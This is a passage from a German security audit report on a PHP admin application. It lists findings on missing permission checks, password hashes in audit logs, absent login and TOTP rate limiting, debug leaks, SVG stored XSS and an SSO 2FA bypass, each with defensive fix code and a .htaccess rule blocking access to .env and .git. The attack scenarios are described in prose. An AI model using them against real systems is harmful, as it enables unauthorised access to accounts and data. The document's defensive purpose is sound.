Status "Potenziell" statt "Bestätigt".

#### Empfehlung

1. Unabhängig vom Code: verifizieren, dass der produktive Document-Root tatsächlich `public/` ist.
2. Zusätzlich defensiv im Code absichern — Root-`.htaccess` um eine explizite Deny-Regel ergänzen:

```apache
RewriteRule ^(\.env|\.git|_docs|_database|_readme|storage|vendor|app|tools|import)(/|$) - [F,L]
<FilesMatch "^\.">
    Require all denied
</FilesMatch>
```

3. Nach Umsetzung die in `_docs/security-risiken.md` Punkt 14 genannten Prüf-URLs verifizieren
   (`/.env`, `/_database/migrations/001_core.sql`, `/app/bootstrap.php` müssen 403/404 liefern).

#### Beispielcode

Siehe oben.

#### Abhängigkeiten und Risiken

Rein additive `.htaccess`-Änderung, kein funktionales Risiko für den Normalbetrieb via `public/`.

---

### FINDING-004: Fehlende Berechtigungsprüfung auf `/admin/offers/customer-internal-note`

- **Kategorie:** Sicherheit
- **Schweregrad:** Hoch
- **Status:** Bestätigt
- **Datei:** `public/index.php`
- **Zeile oder Bereich:** 26620–26650
- **Komponente:** Route `/admin/offers/customer-internal-note`
- **Aufwand:** Sehr gering

#### Beschreibung

```php
if ($path === '/admin/offers/customer-internal-note') {
    require_admin();
    header('Content-Type: application/json; charset=utf-8');
    $customerId = (int)($_GET['customer_id'] ?? 0);
    ...
    $stmt = Database::pdo()->prepare('SELECT id, name, main_customer_number, internal_note FROM customers WHERE id=:id LIMIT 1');
    ...
}
```

`require_admin()` prüft laut Definition (`public/index.php:5754`,
`function require_admin(): void { Auth::requireLogin(); }`) **nur, ob überhaupt ein Login vorliegt**,
keine Rolle/Berechtigung. Alle direkt benachbarten, funktional gleichartigen Endpunkte prüfen
dagegen explizit eine Berechtigung: `/admin/offers/customer-search` → `offers.edit` (Zeile 26660),
`/admin/offers/address-search` → `offers.edit` (26733), `/admin/offers/contact-search` →
`offers.edit` (26764), `/admin/customer-contacts/search` → `customers.view` (16573). Bei
`customer-internal-note` fehlt dieser zweite Check ersatzlos.

#### Auswirkung

Jeder eingeloggte Nutzer — unabhängig von zugewiesener Rolle — kann interne Kundennotizen (typisch
für Bonitätsrisiken, Beschwerden, Verhandlungsinterna) beliebiger Kunden auslesen, indem er
`customer_id` durchzählt.

#### Nachweis

Siehe Codeausschnitt oben; Abgleich mit vier strukturell identischen Nachbarrouten, die alle einen
`Auth::requirePermission(...)`-Aufruf besitzen, den diese Route nicht hat.

#### Beispiel/Angriffsszenario

Ein Nutzeraccount mit eingeschränkter Rolle (z. B. nur für eine Abteilung freigeschaltet) ruft
`GET /admin/offers/customer-internal-note?customer_id=1`, `?customer_id=2`, … auf und liest so
systematisch alle internen Notizen im System aus, ohne dass die UI dafür je einen Link angezeigt
hätte.

#### Empfehlung

`Auth::requirePermission('customers.view');` (oder `offers.view`) direkt nach `require_admin();`
ergänzen, analog zu den Nachbarrouten.

#### Beispielcode

```php
if ($path === '/admin/offers/customer-internal-note') {
    require_admin();
    Auth::requirePermission('customers.view');
    header('Content-Type: application/json; charset=utf-8');
    ...
}
```

#### Abhängigkeiten und Risiken

Isolierte Änderung, kein funktionaler Seiteneffekt für Nutzer mit korrekter Berechtigung. Vor
Ausrollen prüfen, welche Rolle die interne Notiz-Anzeige in der UI tatsächlich nutzt, um die
richtige Permission zu wählen.

---

### FINDING-005: Lead-Einträge/Kommentare mit reinem Lesezugriff schreibbar

- **Kategorie:** Sicherheit
- **Schweregrad:** Hoch
- **Status:** Bestätigt
- **Datei:** `app/Http/Controller/LeadController.php`
- **Zeile oder Bereich:** 544–611 (insb. 60–61 für das Top-Level-Gate)
- **Komponente:** `LeadController::dispatch()`, Aktionen `isEntryCreateRequest`/`isEntryCommentRequest`
- **Aufwand:** Gering

#### Beschreibung

Die Routenprüfung `$isEdit = in_array($path, ['/admin/leads/create','/admin/leads/edit',
'/admin/leads/entry-create','/admin/leads/delete'], true)` (Zeile 60) entscheidet, ob
`customers.edit` statt nur `customers.view` verlangt wird. Der Pfad `/admin/leads/show`, über den
Eintrags-Erstellung und -Kommentierung ebenfalls erreichbar sind, ist in dieser Liste **nicht**
enthalten. Entry-Create (544–589) und Entry-Comment (590–611) prüfen selbst nur `csrf_check()`, keine
eigene `Auth::requirePermission('customers.edit')` — anders als alle anderen Schreibaktionen im
selben `dispatch()` (`update_master_data` Zeile 233, `update_status` Zeile 288,
`set_parent_lead`/Relationen Zeile 332, `create_followup_appointment` Zeile 469).

#### Auswirkung

Jeder Nutzer mit nur `customers.view` kann Lead-Verlaufseinträge und -Kommentare anlegen. In
Kombination mit FINDING-001 (Stored XSS in `editorjs_html()`) ist dies der konkrete Einschleusungsweg
für den dort beschriebenen Angriff — ein Nutzer ohne Schreibrecht kann trotzdem den XSS-Payload
platzieren.

#### Nachweis

Direkter Codevergleich der Aktionsblöcke; das Fehlen von `Auth::requirePermission()` in den beiden
genannten Verzweigungen wurde gegen alle übrigen Schreibpfade derselben Methode verifiziert.

#### Beispiel/Angriffsszenario

Siehe FINDING-001, Schritt 1 — dieses Finding ist die konkrete Ursache, warum ein Nutzer ohne
Bearbeitungsrecht den XSS-Payload überhaupt platzieren kann.

#### Empfehlung

`Auth::requirePermission('customers.edit')` in beiden Verzweigungen ergänzen, analog zu den
Schwesteraktionen. Zusätzlich `/admin/leads/entry-create` (falls separat aufrufbar) in die
`$isEdit`-Liste aufnehmen bzw. die Prüfung generell in `dispatch()` statt in einzelnen Verzweigungen
zentralisieren (siehe FINDING-017).

#### Beispielcode

```php
if ($isEntryCreateRequest || $isEntryCommentRequest) {
    Auth::requirePermission('customers.edit');
    // ... bestehende Logik
}
```

#### Abhängigkeiten und Risiken

Vor Rollout prüfen, ob aktuell produktiv genutzte Rollen mit nur `customers.view` Lead-Einträge
anlegen sollen (fachliche Rückfrage) — falls ja, ist stattdessen eine neue, engere Permission
(`leads.comment`) sinnvoller als pauschal `customers.edit` zu verlangen.

---

### FINDING-006: `SignatureSettingsController` ohne Berechtigungsprüfung

- **Kategorie:** Sicherheit
- **Schweregrad:** Hoch
- **Status:** Bestätigt
- **Datei:** `app/Http/Controller/SignatureSettingsController.php`
- **Zeile oder Bereich:** 12–64
- **Komponente:** `SignatureSettingsController::index()`
- **Aufwand:** Gering

#### Beschreibung

```php
public function index(): string
{
    \require_admin();
    $pdo = Database::pdo();
    ...
```

Es gibt keinen `Auth::requirePermission(...)`-Aufruf, im Gegensatz zu den strukturell identischen
Controllern `DesignSettingsController` (`settings.design`), `DesignPatternController`
(`settings.design`), `DesignSystemController` (`settings.design`) und `LeadStatusController`
(`offers.templates`).

#### Auswirkung

Jeder eingeloggte Nutzer kann per `POST /admin/settings/signatures`:
- die globale HTML-Signaturvorlage aller Nutzer sowie Firmenname/-website/-logo ändern,
- feldbezogene Active-Directory-Writeback-Regeln bearbeiten,
- die Warteschlange für AD-Writeback **anderer Nutzer** genehmigen/ablehnen (`action=ad_status`,
  Zeilen 20–51), was tatsächlich `wenzel_signature_writeback_to_ad()` gegen Microsoft Graph im Namen
  eines fremden Nutzerkontos auslöst.

#### Nachweis

Direkter Vergleich mit vier strukturell gleichartigen Controllern, die alle
`Auth::requirePermission()` besitzen; `SignatureSettingsController` besitzt diesen Aufruf nicht.

#### Beispiel/Angriffsszenario

Ein Standardnutzer ohne Admin-Rechte ruft die Route auf und ändert die globale
Mail-Signaturvorlage für alle Kollegen, oder genehmigt eine AD-Writeback-Anfrage für einen anderen
Nutzer, dessen Active-Directory-Felder dadurch verändert werden.

#### Empfehlung

`Auth::requirePermission('settings.signatures')` (neue, dedizierte Permission empfohlen — die
Funktion berührt AD-Schreibzugriffe für fremde Konten und sollte nicht an eine breite
"Design"-Berechtigung gekoppelt werden) am Anfang von `index()` ergänzen.

#### Beispielcode

```php
public function index(): string
{
    \require_admin();
    Auth::requirePermission('settings.signatures');
    $pdo = Database::pdo();
    ...
```

#### Abhängigkeiten und Risiken

Neue Permission muss in der Rollenverwaltung angelegt und bestehenden Admin-Rollen zugewiesen werden,
sonst verlieren aktuell berechtigte Nutzer den Zugriff.

---

### FINDING-007: Passwort-Hashes landen unredigiert im Audit-/Change-Log

- **Kategorie:** Sicherheit
- **Schweregrad:** Hoch
- **Status:** Bestätigt
- **Datei:** `app/Core/Audit.php`
- **Zeile oder Bereich:** 577–590 (`finalizeSqlMutationAfter`), 695–704 (`extractRecordId`), 731–741 (`sanitizeAuditParams`)
- **Komponente:** `Audit`-Klasse, Fallback-Pfad `technical_bulk_change`
- **Aufwand:** Gering

#### Beschreibung

`extractRecordId()` erkennt nur eine feste Liste gebundener Parameternamen
(`:id, id, :log_id, log_id, :offer_id, offer_id, :customer_id, customer_id, :user_id, user_id,
:role_id, role_id`). Schlägt die Erkennung fehl, protokolliert `finalizeSqlMutationAfter()` einen
`technical_bulk_change`-Eintrag mit **roher SQL und rohen gebundenen Parametern**
(`sanitizeAuditParams()`), wobei diese Funktion nur Parameter redigiert, deren **Name** auf
`/password|secret|token|csrf|key/i` passt — nicht der normale, spaltenbasierte
`isMeaningfulAuditField()`-Filter, der an anderer Stelle korrekt Passwort-/Secret-Felder schützt.

Konkreter, verifizierter Beleg (`public/index.php:55878-55879`):

```php
$pdo->prepare('UPDATE users SET password_hash=:hash, status="active", force_password_change=0, updated_at=NOW() WHERE id=:uid')
    ->execute([':hash'=>password_hash($password, PASSWORD_DEFAULT), ':uid'=>(int)$invite['user_id']]);
```

Parameter heißen `:hash` und `:uid` — keiner steht auf der Whitelist, und `:hash` matcht nicht die
Redaction-Regex (enthält weder "password" noch "secret"/"token"/"csrf"/"key"). Der frisch berechnete
bcrypt-Hash landet damit im Klartext (als Hash-String) in `change_logs.meta_data`.

#### Auswirkung

Jeder Nutzer mit der Berechtigung `logging.view` (Route `/admin/settings/logging`) kann
Passwort-Hashes anderer Nutzer aus dem Change-Log auslesen und offline per Wörterbuch-/Brute-Force-
Angriff knacken — ein Nebenkanal, der den eigentlichen Schutz der `users`-Tabelle umgeht.

#### Nachweis

Codeausschnitt oben; Whitelist-Prüfung in `extractRecordId()` und Redaction-Regex in
`sanitizeAuditParams()` direkt gelesen und gegen das Beispiel durchgespielt.

#### Beispiel/Angriffsszenario

Ein Nutzer mit `logging.view` (z. B. ein IT-Ansprechpartner ohne volle Adminrechte) öffnet
`/admin/settings/logging`, filtert nach `technical_bulk_change`-Einträgen auf der `users`-Tabelle und
liest den zuletzt gesetzten `password_hash`-Wert eines Kollegen aus.

#### Empfehlung

Im `technical_bulk_change`-Fallback dieselbe spaltenbewusste Filterung wie im normalen Diff-Pfad
anwenden (Parameter über `extractUpdateSetColumns`/`extractInsertColumns` auf Spaltennamen zurück
mappen und `isMeaningfulAuditField()` darauf anwenden), oder — einfacher und robuster — in diesem
Fallback grundsätzlich keine rohen Parameterwerte loggen, sondern nur redigierte Spaltennamen.

#### Beispielcode

```php
private static function sanitizeAuditParams(string $sql, array $params): array
{
    $columns = self::extractUpdateSetColumns($sql) ?? self::extractInsertColumns($sql) ?? [];
    $out = [];
    foreach ($params as $key => $value) {
        $column = $columns[$key] ?? ltrim((string)$key, ':');
        $out[$key] = self::isMeaningfulAuditField($column) ? '[REDACTED]' : $value;
    }
    return $out;
}
```

#### Abhängigkeiten und Risiken

Betrifft die gesamte `technical_bulk_change`-Fallback-Logik — nach Umsetzung stichprobenartig
prüfen, dass legitime, nicht-sensible Massenänderungen weiterhin sinnvoll nachvollziehbar bleiben
(siehe auch FINDING-014, das denselben Fallback-Pfad aus Sicht der Audit-Qualität behandelt).

---

### FINDING-008: Kein Brute-Force-Schutz beim Passwort-Login

- **Kategorie:** Sicherheit
- **Schweregrad:** Hoch
- **Status:** Bestätigt
- **Datei:** `public/admin/login/index.php`, `public/admin/login/password/index.php`, `public/admin/_direct_bootstrap.php`
- **Zeile oder Bereich:** `login/index.php:26-51`, `login/password/index.php:15-39`, `_direct_bootstrap.php:217`
- **Komponente:** Passwort-Login-Flow
- **Aufwand:** Mittel

#### Beschreibung

Die `users`-Tabelle besitzt eine Spalte `failed_login_count`. Projektweite Suche zeigt: Sie wird
ausschließlich beim **erfolgreichen** Login auf 0 zurückgesetzt, aber **nirgends inkrementiert**. Es
existiert weder eine `login_attempts`-Tabelle noch eine Rate-Limiting-Schicht in `.htaccess` oder im
Anwendungscode. Passwort-Login (`password_verify()` gegen bcrypt) hat damit keinerlei
Anwendungs-seitige Drosselung oder Sperre.

#### Auswirkung

Ein Angreifer mit bekanntem Benutzernamen/E-Mail kann unbegrenzt viele Online-Passwortversuche
durchführen (Credential-Stuffing mit geleakten Kombinationen, langsame verteilte Brute-Force-Angriffe)
— einzige Bremse ist die inhärente bcrypt-Kostenzeit (~100 ms).

#### Nachweis

`grep -rn "failed_login_count"` liefert genau drei Fundstellen, alle nur beim Reset auf 0 bei
Erfolg; kein Inkrement-Pfad, keine Sperrlogik gefunden.

#### Beispiel/Angriffsszenario

Automatisiertes Credential-Stuffing gegen `/admin/login/` mit einer Liste geleakter
E-Mail-/Passwort-Paare aus Drittanbieter-Breaches — realistisch erfolgreich bei Passwort-
Wiederverwendung durch Mitarbeitende, ohne dass das System dies bemerkt oder blockiert.

#### Empfehlung

Pro Account und pro IP-Adresse Fehlversuche zählen (die Spalte existiert bereits), nach N
Fehlversuchen temporär sperren oder exponentiell verzögern, erfolgreiche Logins weiterhin
zurücksetzen, Fehlversuche auditieren (Alerting-fähig).

#### Beispielcode

```php
// nach fehlgeschlagenem password_verify():
$pdo->prepare('UPDATE users SET failed_login_count = failed_login_count + 1,
    locked_until = IF(failed_login_count + 1 >= 5, DATE_ADD(NOW(), INTERVAL POW(2, failed_login_count+1-5) MINUTE), locked_until)
    WHERE id = :id')->execute([':id' => $user['id']]);

// vor password_verify():
if (!empty($user['locked_until']) && strtotime($user['locked_until']) > time()) {
    $error = 'Zu viele Fehlversuche. Bitte später erneut versuchen.';
}
```

#### Abhängigkeiten und Risiken

Sperrlogik muss mit dem bestehenden `locked_until`-Feld (bereits im Schema vorhanden,
`_database/migrations/001_core.sql`) konsistent sein. Achtung vor Denial-of-Service durch gezieltes
Sperren fremder Accounts (Account-Enumeration + wiederholte Falscheingabe) — IP-basiertes Limit
zusätzlich zu Account-Sperre empfohlen.

---

### FINDING-009: Kein Rate-Limit auf TOTP-2FA-Code-Eingabe

- **Kategorie:** Sicherheit
- **Schweregrad:** Hoch
- **Status:** Bestätigt
- **Datei:** `public/admin/2fa/index.php`
- **Zeile oder Bereich:** 26–39
- **Komponente:** TOTP-Verifizierung nach Passwort-Login
- **Aufwand:** Mittel

#### Beschreibung

Nach erfolgreichem Passwort-Login befindet sich die Session im Zustand `pre_2fa_user_id` und kann
beliebig oft `POST /admin/2fa/` aufrufen. `Totp::verify()` (`app/Auth/Totp.php:16-29`) nutzt ein
±1-Schritt-Zeitfenster (90 Sekunden), also eine Trefferwahrscheinlichkeit von ca. 3 zu 1.000.000 pro
Versuch — aber nichts begrenzt die Anzahl der Versuche pro Session/IP/Zeit.
`Audit::log('login.2fa_failed', ...)` protokolliert Fehlversuche nur, ohne sie zur Sperre zu nutzen.

#### Auswirkung

Sobald ein Angreifer das Passwort eines Zielkontos kennt (z. B. aus einem Breach, Phishing oder
FINDING-008), lässt sich der zweite Faktor bei ausreichender Anfragerate innerhalb weniger Stunden
online brute-forcen — 2FA bietet dann keinen wirksamen zusätzlichen Schutz mehr.

#### Nachweis

Direkte Lektüre von `public/admin/2fa/index.php:26-39` und `app/Auth/Totp.php:16-29`; kein
Rate-Limiting-Mechanismus im Pfad gefunden.

#### Empfehlung

Nach einer kleinen Anzahl von Fehlversuchen (z. B. 5–10) die `pre_2fa_user_id`-Session sperren und
erneute Passwort-Eingabe verlangen; kurze Verzögerung zwischen Versuchen einbauen.

#### Beispielcode

```php
$_SESSION['2fa_attempts'] = ($_SESSION['2fa_attempts'] ?? 0) + 1;
if ($_SESSION['2fa_attempts'] > 8) {
    unset($_SESSION['pre_2fa_user_id']);
    Audit::log('login.2fa_locked', $user['id'] ?? null);
    direct_redirect('/admin/login/?locked=1');
}
```

#### Abhängigkeiten und Risiken

Sollte zusammen mit FINDING-008 umgesetzt werden, da beide denselben Login-Flow betreffen.

---

### FINDING-010: Unauthentifizierte Login-Seite gibt Exception-Details/Dateipfade preis

- **Kategorie:** Sicherheit
- **Schweregrad:** Hoch
- **Status:** Bestätigt
- **Datei:** `public/admin/login/password/index.php`
- **Zeile oder Bereich:** 15–58
- **Komponente:** Passwort-Login-Route
- **Aufwand:** Sehr gering

#### Beschreibung

```php
} catch (Throwable $e) {
    error_log('Admin password login failed: ' . $e->getMessage());
    http_response_code(500);
    $error = 'Technischer Fehler im Login.';
    $debugMessage = $e->getMessage() . "\n" . $e->getFile() . ':' . $e->getLine();
}
...
if ($debugMessage !== '') {
    echo '<div class="w-debug">' . e($debugMessage) . '</div>';
}
```

`$debugMessage` wird bei **jedem** Throwable (z. B. einem DB-Verbindungsfehler) gesetzt und
unabhängig von `APP_DEBUG`/Umgebung immer ausgegeben, wenn nicht leer — es gibt keine Prüfung auf
Produktionsmodus. `APP_DEBUG` aus `.env` wird zudem projektweit **nirgends gelesen** (siehe
FINDING-021), sodass dieser Wert ohnehin keine Wirkung hätte, selbst wenn geprüft würde.

#### Auswirkung

Ein anonymer Besucher, der z. B. während einer DB-Wartung oder eines transienten Fehlers die
Login-Seite aufruft, sieht Exception-Nachricht, vollständigen Serverdateipfad und Zeilennummer —
nützliche Aufklärungsinformationen für einen Angreifer (CWE-209).

#### Nachweis

Codeausschnitt oben, direkt gelesen.

#### Empfehlung

Debug-Ausgabe entfernen oder hinter eine explizite, aus der Umgebung gelesene Bedingung stellen
(z. B. nur wenn eine dedizierte, nicht in Produktion gesetzte Konstante aktiv ist), und niemals auf
einer unauthentifizierten Seite anzeigen.

#### Beispielcode

```php
} catch (Throwable $e) {
    error_log('Admin password login failed: ' . $e->getMessage() . ' in ' . $e->getFile() . ':' . $e->getLine());
    http_response_code(500);
    $error = 'Technischer Fehler im Login.';
    // kein $debugMessage mehr im Response
}
```

#### Abhängigkeiten und Risiken

Keine — reine Ausgabereduktion, kein funktionaler Seiteneffekt.

---

### FINDING-011: Stored-XSS-Risiko durch ungefilterten SVG-Branding-Upload

- **Kategorie:** Sicherheit
- **Schweregrad:** Hoch
- **Status:** Bestätigt
- **Datei:** `public/index.php`
- **Zeile oder Bereich:** Upload 57540–57606, Serving 7313–7360, UI-Link 57800
- **Komponente:** Branding-/Logo-/Favicon-Upload
- **Aufwand:** Mittel

#### Beschreibung

Der Upload für `main_logo`, `main_logo_dark`, `main_icon`, `site_favicon`,
`login_background_image` sowie Zielort-Icons akzeptiert `svg` als gültige Endung und speichert sie
mit `mime_type = 'image/svg+xml'`; die Auslieferung setzt denselben Content-Type, ohne den
SVG-Inhalt zu bereinigen (kein Entfernen von `<script>`/Event-Handler-Attributen). Der Upload selbst
ist über `Auth::requirePermission('settings.design')` geschützt — aber die Auslieferungsrouten
`/asset/favicon` und `/asset/portal-logo` sind **unauthentifiziert und öffentlich**, und die
Admin-UI verlinkt direkt darauf (`target="_blank" href="/asset/favicon"`, Zeile 57800) — anders als
`<img src>` führt das zur direkten Dokumentnavigation, wodurch der Browser das SVG als eigenes
Dokument samt Skript ausführt.

#### Auswirkung

Ein Nutzer mit nur `settings.design`-Berechtigung (nicht zwingend Sysadmin) kann ein Logo/Favicon
mit eingebettetem `<script>` hochladen. Jeder Admin, der den direkten Asset-Link öffnet (oder ein
extern verlinkter Besucher, der auf `/asset/favicon`/`/asset/portal-logo` navigiert), führt
Angreifer-JS im Ursprung der Anwendung aus — ein Rechteausweitungspfad von einer
niedrigschwelligen "Design"-Rolle in Richtung voller Admin-Aktionen.

#### Nachweis

Upload-/Auslieferungscode direkt gelesen; `Auth::requirePermission('settings.design')` bei
Zeile 57384-57385 bestätigt, kein entsprechender Schutz oder Sanitizing bei der öffentlichen
Auslieferung gefunden.

#### Empfehlung

SVGs beim Upload bereinigen (z. B. via `DOMDocument`, Entfernen von `<script>`, `on*`-Attributen,
externen Referenzen) oder SVG für diese Felder generell nicht zulassen und stattdessen rastern.
Zusätzlich global `X-Content-Type-Options: nosniff` auf `/asset/*`-Antworten setzen (siehe
FINDING-021).

#### Beispielcode

```php
function sanitize_svg_upload(string $svgContent): string {
    $dom = new DOMDocument();
    if (!@$dom->loadXML($svgContent, LIBXML_NONET | LIBXML_NOENT)) {
        throw new RuntimeException('Ungültiges SVG.');
    }
    $xpath = new DOMXPath($dom);
    foreach ($xpath->query('//*[local-name()="script"]') as $node) { $node->parentNode->removeChild($node); }
    foreach ($xpath->query('//@*') as $attr) {
        if (stripos($attr->nodeName, 'on') === 0) { $attr->ownerElement->removeAttributeNode($attr); }
    }
    return $dom->saveXML();
}
```

#### Abhängigkeiten und Risiken

Betrifft alle Branding-Upload-Stellen (Logo, Favicon, Login-Hintergrund, Zielort-Icons) — eine
zentrale Sanitizing-Funktion für alle Upload-Pfade wiederverwenden.

---

### FINDING-012: TOTP-Secret trotz irreführendem Spaltennamen im Klartext gespeichert

- **Kategorie:** Sicherheit
- **Schweregrad:** Mittel
- **Status:** Bestätigt
- **Datei:** `app/Auth/Totp.php:6-14`, `public/index.php:56672-56729`, `public/admin/2fa/index.php:29`
- **Zeile oder Bereich:** siehe oben
- **Komponente:** TOTP-Secret-Speicherung
- **Aufwand:** Mittel

#### Beschreibung

Die Spalte heißt `two_factor_secret_encrypted`, es wird aber nirgends verschlüsselt — das rohe
Base32-Secret wird unverändert geschrieben und gelesen. Im Gegensatz dazu verwendet
`wenzel_dashboard_greeting_ai_encrypt()`/`_decrypt()` (`public/index.php:18033-18057`) korrekt
AES-256-GCM zum Schutz eines API-Keys — das Muster ist im Projekt also vorhanden, wurde aber auf
2FA-Secrets nicht angewendet.

#### Auswirkung

Jede SQL-Injection an anderer Stelle, ein Datenbank-Backup-Leak oder DBA-Level-Zugriff liefert sofort
alle TOTP-Secrets aller Nutzer — ein Angreifer kann damit für jeden Account gültige 2FA-Codes
generieren, ohne das physische Authenticator-Gerät zu benötigen. 2FA wird dadurch bei
DB-Kompromittierung faktisch wirkungslos.

#### Empfehlung

`two_factor_secret_encrypted` mit demselben AES-256-GCM-Muster verschlüsseln, das bereits für den
AI-API-Key existiert; Schlüssel außerhalb der Datenbank verwalten (Env/Secret-Manager).

#### Abhängigkeiten und Risiken

Migration bestehender Klartext-Secrets nötig (einmaliger Umschlüsselungslauf); Verschlüsselungs-
schlüssel-Rotation/-Verwaltung als Betriebsprozess einführen.

---

### FINDING-013: `external_access_allowed`-Flag wird gespeichert, aber nie durchgesetzt

- **Kategorie:** Sicherheit
- **Schweregrad:** Mittel
- **Status:** Behoben (18.07.2026)
- **Datei:** `public/index.php:56535,56633,56698,56730` (Schreibpfade), UI-Label Zeile 56888–56889
- **Komponente:** Nutzerverwaltung
- **Aufwand:** Gering

#### Beschreibung

Das Feld wird nur geschrieben, nirgends in Login, `Auth::check()` oder `requireLogin()` gelesen
oder ausgewertet.

#### Auswirkung

Toter Sicherheitsschalter: Administratoren, die dieses Häkchen deaktivieren, glauben, einen Nutzer
auf vertrauenswürdige Netzwerke zu beschränken — die Einschränkung greift aber nirgends. Trügerisches
Sicherheitsgefühl.

#### Empfehlung

Entweder die beabsichtigte Durchsetzung implementieren (Login verweigern/zweiten Schritt verlangen,
wenn `external_access_allowed=0` und `TrustedNetworkService::isTrusted()` false ist) oder das
irreführende UI-Element entfernen, bis es implementiert ist.

#### Umsetzung

Das wirkungslose Flag wurde zugunsten der bestehenden Geräteauthentifizierung vollständig aus UI,
Schreibpfaden und Neuinstallationsschema entfernt. Migration 233 entfernt die Bestandsspalte.

#### Abhängigkeiten und Risiken

Betrifft `app/Services/TrustedNetworkService.php`, das bereits die IP-Prüfung liefert und
wiederverwendet werden kann.

---

### FINDING-014: M365-SSO-Login umgeht den je Nutzer konfigurierten TOTP-Zweitfaktor

- **Kategorie:** Sicherheit
- **Schweregrad:** Mittel
- **Status:** Wahrscheinlich
- **Datei:** `public/index.php:7541-7553` (`wenzel_auth_m365_complete_login`), 7595–7626 (OAuth-Callback)
- **Komponente:** Microsoft-365-SSO-Login
- **Aufwand:** Mittel

#### Beschreibung

Anders als der Passwort-Login-Pfad prüft der M365-OAuth-Callback zu keinem Zeitpunkt
`two_factor_enabled`/`two_factor_secret_encrypted` — er geht direkt von
`wenzel_device_pairing_required_redirect()` (nur Geräte-Pairing) zu
`wenzel_auth_m365_complete_login()`, welches `$_SESSION['2fa_passed'] = true` unbedingt setzt. Ein
Kommentar bei Zeile 7511–7516 macht ausdrücklich klar, dass Geräte-Pairing "von jedem Login-Pfad"
geprüft werden muss, "sonst kann die Prüfung durch Wahl eines anderen Login-Wegs umgangen werden" —
eine analoge Aussage fehlt für den TOTP-Zweitfaktor.

#### Auswirkung

Hat ein Nutzer `two_factor_enabled=1` gesetzt (Administrator erwartet also, dass TOTP-MFA immer
greift), wird diese Anforderung beim Login via "Mit Microsoft 365 anmelden" stillschweigend nie
durchgesetzt. Das kann eine bewusste Design-Entscheidung sein (Annahme: Entra-ID/Conditional-Access
erzwingt MFA bereits vorgelagert) — dies ist im Code aber nicht dokumentiert oder verifiziert und
erzeugt eine inkonsistente Sicherheitsrichtlinie zwischen den Login-Methoden desselben Kontos.

#### Empfehlung

Entweder explizit dokumentieren/entscheiden, dass M365-SSO die App-eigene 2FA ersetzt (und
sicherstellen, dass Conditional-Access-MFA tenant-seitig tatsächlich erzwungen wird), oder denselben
TOTP-Check aus dem Passwort-Flow auch auf den OAuth-Callback anwenden.

#### Abhängigkeiten und Risiken

Erfordert Abstimmung mit der M365-Tenant-Konfiguration (Conditional Access), bevor eine
Code-Änderung sinnvoll entschieden werden kann — organisatorische Klärung vor technischer Umsetzung.

---

### FINDING-015: `DashboardGreetingController` ohne Berechtigungsprüfung

- **Kategorie:** Sicherheit
- **Schweregrad:** Mittel
- **Status:** Bestätigt
- **Datei:** `app/Http/Controller/DashboardGreetingController.php:12-15`
- **Komponente:** Dashboard-Begrüßungs-/KI-Einstellungen
- **Aufwand:** Sehr gering

#### Beschreibung

Nur `require_admin()` + `require_offers_ready()`, kein `Auth::requirePermission()`. Jeder
eingeloggte Nutzer kann Begrüßungstexte und KI-Generierungseinstellungen bearbeiten, inklusive
Überschreiben eines neuen KI-API-Keys (`action=save_ai_settings`, Zeile 112 — wird zwar
verschlüsselt gespeichert, aber jeder Nutzer kann den konfigurierten Key/Endpoint/Modell
überschreiben).

#### Empfehlung

`Auth::requirePermission('settings.dashboard')` (oder passende bestehende Permission) ergänzen.

#### Abhängigkeiten und Risiken

Geringe Sensitivität im Vergleich zu FINDING-006, aber gleiches Muster — sollte im selben
Arbeitsschritt behoben werden (siehe FINDING-017).

---

### FINDING-016: Fehlende Berechtigungsprüfung auf `/admin/dashboard/monthly-vat-progress`

- **Kategorie:** Sicherheit
- **Schweregrad:** Niedrig/Mittel
- **Status:** Bestätigt
- **Datei:** `public/index.php:8493-8541`
- **Komponente:** Dashboard-Widget UID-/VAT-Prüfstatus
- **Aufwand:** Sehr gering

#### Beschreibung

Nur `require_admin()`, kein `Auth::requirePermission(...)` — jeder eingeloggte Nutzer sieht
Lauf-Status und Report-Links der monatlichen USt-ID-Prüfung. Vermutlich als gemeinsames
Dashboard-Widget beabsichtigt, sollte aber mit dem Fachbereich abgestimmt werden, ob das analog zu
anderen Einstellungsseiten berechtigungspflichtig sein sollte.

#### Empfehlung

Mit Fachverantwortlichem klären; falls Einschränkung gewünscht, `Auth::requirePermission(...)`
ergänzen.

---

### FINDING-017: `require_admin()` prüft keine Admin-Rolle — systemische Ursache mehrerer Autorisierungslücken

- **Kategorie:** Sicherheit / Architektur
- **Schweregrad:** Mittel
- **Status:** Bestätigt
- **Datei:** `public/index.php:5754`; `app/Http/Controller/AbstractController.php`
- **Komponente:** Autorisierungs-Infrastruktur
- **Aufwand:** Mittel

#### Beschreibung

```php
function require_admin(): void { Auth::requireLogin(); }
```

Der Name suggeriert eine Admin-Rechteprüfung, tatsächlich wird nur der Login-Status geprüft. Echte
Autorisierung hängt vollständig davon ab, dass jede einzelne Controller-/Routenmethode zusätzlich
`Auth::requirePermission(...)` aufruft — `AbstractController` (`app/Http/Controller/`) zentralisiert
das nicht, `Router::dispatch()` kennt kein Middleware-/Guard-Konzept. FINDING-004, 005, 006, 015 und
016 sind direkte Folgen dieses Musters (ein Entwickler ergänzt den Login-Check und vergisst schlicht
den zweiten, rollenspezifischen Check).

#### Auswirkung

Strukturelles Risiko: Jede neue Route läuft Gefahr, denselben Fehler zu wiederholen, solange der
Name `require_admin()` fälschlich suggeriert, damit sei schon alles geprüft.

#### Empfehlung

Kurzfristig: `require_admin()` in `require_login()` umbenennen (Signal an alle Entwickler, dass eine
zweite Prüfung nötig ist). Mittelfristig: routenbasierte Permission-Deklaration in `routes.php`
einführen, die `Router::dispatch()` zentral erzwingt, sodass eine fehlende Permission-Angabe
"fail closed" statt "fail open" ist. Für den Legacy-Teil zusätzlich ein Skript erstellen, das jeden
`if ($path === ...)`-Block auf einen fehlenden `Auth::requirePermission`-Aufruf nach `require_admin()`
prüft (vom Monolith-Audit-Agenten empfohlen, siehe Abschnitt 3).

#### Abhängigkeiten und Risiken

Umbenennung von `require_admin()` betrifft laut Stichprobe mindestens 79 Aufrufstellen im Monolithen
— IDE-weite Umbenennung plus Funktionstest der betroffenen Routen empfohlen, kein reiner
Suchen/Ersetzen ohne Review.

---

### FINDING-018: Audit-Log-Datensatzerkennung deckt die meisten Tabellen nicht ab — Rollback-Funktion faktisch für viele Tabellen wirkungslos

- **Kategorie:** Sicherheit / Datenintegrität
- **Schweregrad:** Mittel
- **Status:** Bestätigt
- **Datei:** `app/Core/Audit.php:695-704`
